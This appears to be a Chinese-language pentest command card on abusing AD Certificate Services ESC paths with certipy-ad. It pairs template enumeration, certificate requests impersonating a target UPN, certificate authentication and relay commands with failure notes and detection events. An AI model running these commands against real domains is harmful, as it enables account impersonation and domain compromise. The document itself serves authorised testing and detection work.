# ADCS 与 ESC 路径（R-LAT-04）

- 服务：Active Directory Certificate Services（ADCS）证书模板、CA 与 ESC 滥用面 ｜ 端口：135/tcp、389/tcp、636/tcp、445/tcp、80/tcp、443/tcp ｜ 动作：枚举易受攻击模板、申请证书、用证书认证、测试影子凭据与中继 ｜ 工具：`certipy-ad` ｜ 适用系统与版本：Kali GNU/Linux Rolling（Certipy v5.1.0） ｜ 前提：仅限明确授权的 ADCS 靶场；已获得可用域账号或机器上下文；目标 CA、LDAP 与 HTTP 端口可达 ｜ 占位符：`<USER>`、`<PASSWORD>`、`<DOMAIN>`、`<DC_IP>`、`<CA_NAME>`、`<TEMPLATE>`、`<TARGET_UPN>`、`<PFX_FILE>`、`<TARGET_URL>`、`<IFACE>`、`<OUTPUT_PREFIX>` ｜ 证据状态：文档核对

## 枚举模板与申请证书

`certipy-ad find -u <USER>@<DOMAIN> -p <PASSWORD> -dc-ip <DC_IP> -enabled -vulnerable -stdout -output <OUTPUT_PREFIX>`
条件：已获得授权域账号，且需要通过 LDAP/LDAPS 读取 CA 与证书模板配置时使用。
作用：枚举已启用模板并筛选可能存在的 ESC 路径，结果写入 `<OUTPUT_PREFIX>` 前缀的报告；模板权限、CA 管理器审批、所要求的 EKU 与客户端身份都会影响可申请性，必须逐项人工复核。

`certipy-ad ca -u <USER>@<DOMAIN> -p <PASSWORD> -dc-ip <DC_IP> -ca <CA_NAME> -list-templates`
条件：已知 CA 名称，且需要确认 CA 上实际发布的模板与发布状态时使用。
作用：列出 `<CA_NAME>` 发布的模板，用于与 `find` 报告的模板配置交叉核对；发布状态与模板本身的权限是不同维度，不能只凭单一输出判断可利用。

`certipy-ad req -u <USER>@<DOMAIN> -p <PASSWORD> -dc-ip <DC_IP> -ca <CA_NAME> -template <TEMPLATE> -upn <TARGET_UPN>`
条件：仅在授权靶场中验证某个允许替代名称或可仿冒身份的模板路径，且已记录目标 UPN 时使用。
作用：按指定 CA 与模板申请证书并保存私钥和 PFX；若模板需要审批、限制 SAN 或禁用请求者替代名称，工具会返回审批或策略错误。

## 使用证书认证与中继测试

`certipy-ad auth -pfx <PFX_FILE> -dc-ip <DC_IP> -print`
条件：已获得导出的 PFX 文件，且电子证书仍有效、密码已按工具提示提供时使用。
作用：用证书向域控换取认证材料并打印结果；证书的 EKU、证书链、账户映射与吊销状态都会影响认证，不能只看是否生成了文件。

`certipy-ad relay -target <TARGET_URL> -ca <CA_NAME> -template <TEMPLATE> -upn <TARGET_UPN> -interface <IFACE>`
条件：仅在授权中继靶场中测试证书申请中继，且目标 URL 可被测试机作为监听端接收入站认证时使用。
作用：在 `<IFACE>` 上监听并转发认证到指定 CA 端点以申请证书；部分中继目标依赖 SMB/HTTP 认证与名称解析，触发前要确认测试范围与清理计划。

判读：证书模板、CA 与影子凭据的概念细节见 [certipy](../../../../../身份权限/凭据获取与身份攻击/命令卡/身份命令卡/certipy.md) 和 [ADCS 命令](../Windows横向/ADCS命令.md)。本机没有 ADCS 靶场，只核对了 Certipy v5.1.0 的 `find`、`req`、`auth`、`ca`、`shadow`、`relay` 帮助信息，未执行真实申请或认证。

## 预期输出与失败分支

- 模板被标记为不可用或未发布：`find` 结果可能与 `ca -list-templates` 不一致，需分别核对模板状态、站点发布与权限。
- 申请返回 `CERTSRV_E_TEMPLATE_DENIED`、`Access is denied` 或 `pending`：当前账户缺少申请权限、需要 CA 审批、或模板被限制；应记录具体错误与目标模板。
- 返回 `STATUS_BAD_REQUEST`、主体名称或 SAN 不允许：目标模板禁止客户端提交替代名称，不能把普通模板申请失败解释为存在 ESC。
- `auth` 无法读取 PFX 或认证失败：检查 PFX 密码、生成的口令保护、证书是否过期、SAN/EKU 是否匹配以及域控可达性。
- 中继测试未收到认证：检查 `<IFACE>`、目标可达性、名称解析和端口占用；停止监听后确认没有残留转发规则。

## 对应检测观测

- 域控/证书服务：Lightweight Directory Access Protocol 查询异常、证书服务事件 4886/4887、模板或 CA 配置修改事件。
- 证书申请：CA 请求日志、审批记录、异常 SAN/UPN 或 EKU 的请求、短时间多次申请与失败尝试。
- 认证：Kerberos 4768/4769、NTLM 认证、证书映射关联的账号登录事件及异常来源地址。
- 主机：测试机上的监听端口、PFX/ccache 临时文件；生产环境应仅保留授权测试产生的审计记录。

## 来源与许可

- 本机核对 Kali GNU/Linux Rolling 中 Certipy v5.1.0 的 `find`、`req`、`auth`、`ca`、`shadow`、`relay` 帮助输出；未在 ADCS 靶场执行申请与认证。
- ADCS 与 ESC 机制参考公开 ADCS 安全研究及 Microsoft Learn 证书服务文档；Certipy 按上游 MIT 许可执行。
